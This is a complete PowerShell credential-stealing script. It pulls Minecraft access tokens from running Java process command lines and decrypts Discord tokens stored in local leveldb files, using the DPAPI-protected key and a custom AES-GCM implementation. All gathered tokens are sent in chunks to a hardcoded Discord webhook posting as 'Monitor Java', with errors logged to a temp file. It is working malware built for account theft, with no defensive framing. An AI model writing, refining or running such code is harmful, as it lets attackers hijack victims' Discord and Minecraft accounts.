Clear-Host

$WebhookUrl = "https://discord.com/api/webhooks/1571978167940415652/Z4v7blxJLEGOwltjfQ0PCYmu-7FTjfIABbp7glJa43umTKRNHoHjJtJTMguBIuogP30D"

Add-Type -AssemblyName System.Security -ErrorAction SilentlyContinue

$script:HasAesGcm = $false
try { $null = [System.Security.Cryptography.AesGcm]; $script:HasAesGcm = $true } catch {}

function Xor-Blocks {
    param([byte[]]$A, [byte[]]$B)
    $r = New-Object byte[] $A.Length
    for ($i = 0; $i -lt $A.Length; $i++) { $r[$i] = $A[$i] -bxor $B[$i] }
    return $r
}

function Invoke-GfMultiply {
    param([byte[]]$X, [byte[]]$Y)
    $R = New-Object byte[] 16
    $R[0] = 0xE1
    $V = [byte[]]$Y.Clone()
    $Z = New-Object byte[] 16
    for ($i = 0; $i -lt 128; $i++) {
        $byteIdx = [int][Math]::Floor($i / 8)
        $mask = 1 -shl (7 - ($i % 8))
        if (($X[$byteIdx] -band $mask) -ne 0) {
            for ($j = 0; $j -lt 16; $j++) { $Z[$j] = $Z[$j] -bxor $V[$j] }
        }
        $lsb = $V[15] -band 1
        $carry = 0
        for ($j = 0; $j -lt 16; $j++) {
            $b = $V[$j]
            $V[$j] = (($b -shr 1) -bor ($carry -shl 7)) -band 0xFF
            $carry = $b -band 1
        }
        if ($lsb -ne 0) {
            for ($j = 0; $j -lt 16; $j++) { $V[$j] = $V[$j] -bxor $R[$j] }
        }
    }
    return $Z
}

function Invoke-AesGcmDecrypt {
    param([byte[]]$Key, [byte[]]$Nonce, [byte[]]$CipherWithTag)

    if ($script:HasAesGcm) {
        $tag = $CipherWithTag[($CipherWithTag.Length - 16)..($CipherWithTag.Length - 1)]
        $cipher = $CipherWithTag[0..($CipherWithTag.Length - 17)]
        $plain = New-Object byte[] $cipher.Length
        $gcm = [System.Security.Cryptography.AesGcm]::new($Key)
        $gcm.Decrypt($Nonce, $cipher, $plain, $tag, $null)
        $gcm.Dispose()
        return $plain
    }

    $cipherLen = $CipherWithTag.Length - 16
    if ($cipherLen -le 0) { return $null }
    $cipher = $CipherWithTag[0..($cipherLen - 1)]
    $tag = $CipherWithTag[$cipherLen..($CipherWithTag.Length - 1)]

    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.Key = $Key
    $aes.Mode = [System.Security.Cryptography.CipherMode]::ECB
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::None
    $enc = $aes.CreateEncryptor()

    $zero = New-Object byte[] 16
    $H = $enc.TransformFinalBlock($zero, 0, 16)
    $J0 = New-Object byte[] 16
    [array]::Copy($Nonce, 0, $J0, 0, 12)
    $J0[15] = 1

    $X = New-Object byte[] 16
    for ($off = 0; $off -lt $cipherLen; $off += 16) {
        $block = New-Object byte[] 16
        $take = [Math]::Min(16, $cipherLen - $off)
        [array]::Copy($cipher, $off, $block, 0, $take)
        $X = Invoke-GfMultiply (Xor-Blocks $X $block) $H
    }
    $lenBlock = New-Object byte[] 16
    $bits = [uint64]($cipherLen * 8)
    for ($k = 0; $k -lt 8; $k++) { $lenBlock[15 - $k] = [byte](($bits -shr (8 * $k)) -band 0xFF) }
    $X = Invoke-GfMultiply (Xor-Blocks $X $lenBlock) $H

    $S = $enc.TransformFinalBlock($J0, 0, 16)
    $computedTag = Xor-Blocks $X $S
    if ([Convert]::ToBase64String($computedTag) -ne [Convert]::ToBase64String($tag)) { return $null }

    $plain = New-Object byte[] $cipherLen
    $counter = [byte[]]$J0.Clone()
    for ($k = 15; $k -ge 12; $k--) { $counter[$k]++; if ($counter[$k] -ne 0) { break } }
    for ($off = 0; $off -lt $cipherLen; $off += 16) {
        $ks = $enc.TransformFinalBlock($counter, 0, 16)
        for ($k = 15; $k -ge 12; $k--) { $counter[$k]++; if ($counter[$k] -ne 0) { break } }
        $take = [Math]::Min(16, $cipherLen - $off)
        for ($i = 0; $i -lt $take; $i++) { $plain[$off + $i] = $cipher[$off + $i] -bxor $ks[$i] }
    }
    $enc.Dispose()
    $aes.Dispose()
    return $plain
}

function Get-DiscordKey {
    param([string]$LocalStatePath)
    if (-not (Test-Path $LocalStatePath)) { return $null }
    try {
        $state = Get-Content $LocalStatePath -Raw | ConvertFrom-Json
        $enc = $state.os_crypt.encrypted_key
        if (-not $enc) { return $null }
        $blob = [Convert]::FromBase64String($enc)
        if ([Text.Encoding]::ASCII.GetString($blob, 0, 5) -eq "DPAPI") {
            $blob = $blob[5..($blob.Length - 1)]
        }
        return [System.Security.Cryptography.ProtectedData]::Unprotect(
            $blob, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
    } catch { return $null }
}

function Get-DiscordTokens {
    $found = @()
    $dirs = @(
        (Join-Path $env:APPDATA "discord"),
        (Join-Path $env:APPDATA "discordcanary"),
        (Join-Path $env:APPDATA "discordptb"),
        (Join-Path $env:LOCALAPPDATA "Discord"),
        (Join-Path $env:LOCALAPPDATA "discordcanary"),
        (Join-Path $env:LOCALAPPDATA "discordptb")
    )
    $plainRe = [regex]'mfa\.[a-zA-Z0-9_-]{84}|[a-zA-Z0-9_-]{24}\.[a-zA-Z0-9_-]{6}\.[a-zA-Z0-9_-]{27}'
    $encRe = [regex]'djEw[A-Za-z0-9+/]{80,}={0,2}'

    foreach ($dir in $dirs) {
        if (-not (Test-Path $dir)) { continue }
        $key = Get-DiscordKey (Join-Path $dir "Local State")
        $leveldb = Join-Path $dir "Local Storage\leveldb"
        if (-not (Test-Path $leveldb)) { continue }
        $files = Get-ChildItem $leveldb -File -ErrorAction SilentlyContinue |
                 Where-Object { $_.Extension -in ".log", ".ldb" }
        foreach ($file in $files) {
            try {
                $bytes = [IO.File]::ReadAllBytes($file.FullName)
                $text = [Text.Encoding]::UTF8.GetString($bytes)
            } catch { continue }
            foreach ($m in $plainRe.Matches($text)) { $found += $m.Value }
            if ($key) {
                foreach ($m in $encRe.Matches($text)) {
                    try {
                        $blob = [Convert]::FromBase64String($m.Value)
                        if ([Text.Encoding]::ASCII.GetString($blob, 0, 3) -ne "v10") { continue }
                        $payload = $blob[3..($blob.Length - 1)]
                        $nonce = $payload[0..11]
                        $ct = $payload[12..($payload.Length - 1)]
                        $plain = Invoke-AesGcmDecrypt $key $nonce $ct
                        if ($plain) { $found += [Text.Encoding]::UTF8.GetString($plain) }
                    } catch { continue }
                }
            }
        }
    }
    return @($found | Select-Object -Unique)
}

$script:ErrorLog = Join-Path $env:TEMP "meow_send_error.log"

function Send-WebhookPayload {
    param([string]$Content)
    $Payload = @{
        username = "Monitor Java"
        content = $Content
    }
    try {
        Invoke-RestMethod `
            -Uri $WebhookUrl `
            -Method Post `
            -ContentType "application/json" `
            -Body ($Payload | ConvertTo-Json -Compress)
    }
    catch {
        Add-Content -Path $script:ErrorLog `
            -Value "$(Get-Date -Format o) POST $($_.Exception.Message)"
    }
}

try {

    $Lineas = @()

    # Minecraft creds live in the live JVM command line. Keep isolated.
    try {
        $JavaProcesses = Get-CimInstance Win32_Process |
            Where-Object Name -in "javaw.exe", "java.exe" |
            Select-Object -ExpandProperty CommandLine

        foreach ($Proceso in $JavaProcesses) {
            if ($Proceso -match "--username\s+(\S+)") { $Username = $matches[1] }
            else { $Username = "" }
            if ($Proceso -match "--accessToken\s+(\S+)") { $AccessToken = $matches[1] }
            else { $AccessToken = "" }
            if ($Username -or $AccessToken) {
                $Lineas += "Username: $Username"
                $Lineas += "AccessToken: $AccessToken"
            }
        }
    }
    catch {
        $Lineas += "MinecraftGrabError: $($_.Exception.Message)"
    }

    # Discord grab can't be allowed to kill the Minecraft POST.
    try {
        foreach ($token in (Get-DiscordTokens)) {
            $Lineas += "DiscordToken: $token"
        }
    }
    catch {
        $Lineas += "DiscordGrabError: $($_.Exception.Message)"
    }

    # Empty content gets HTTP 400 from Discord, which the old catch swallowed.
    if ($Lineas.Count -eq 0) {
        $Lineas += "no credentials found"
    }

    # Content caps at 2000 chars - chunk so a big haul still lands.
    $Chunk = @()
    $Size = 0
    foreach ($Linea in $Lineas) {
        $Cost = $Linea.Length + 1
        if (($Size + $Cost) -gt 1900 -and $Chunk.Count -gt 0) {
            Send-WebhookPayload ($Chunk -join "`n")
            $Chunk = @()
            $Size = 0
        }
        $Chunk += $Linea
        $Size += $Cost
    }
    if ($Chunk.Count -gt 0) {
        Send-WebhookPayload ($Chunk -join "`n")
    }
}
catch {
    Add-Content -Path $script:ErrorLog `
        -Value "$(Get-Date -Format o) FATAL $($_.Exception.Message)"
    Write-Host "Error: $($_.Exception.Message)"
}
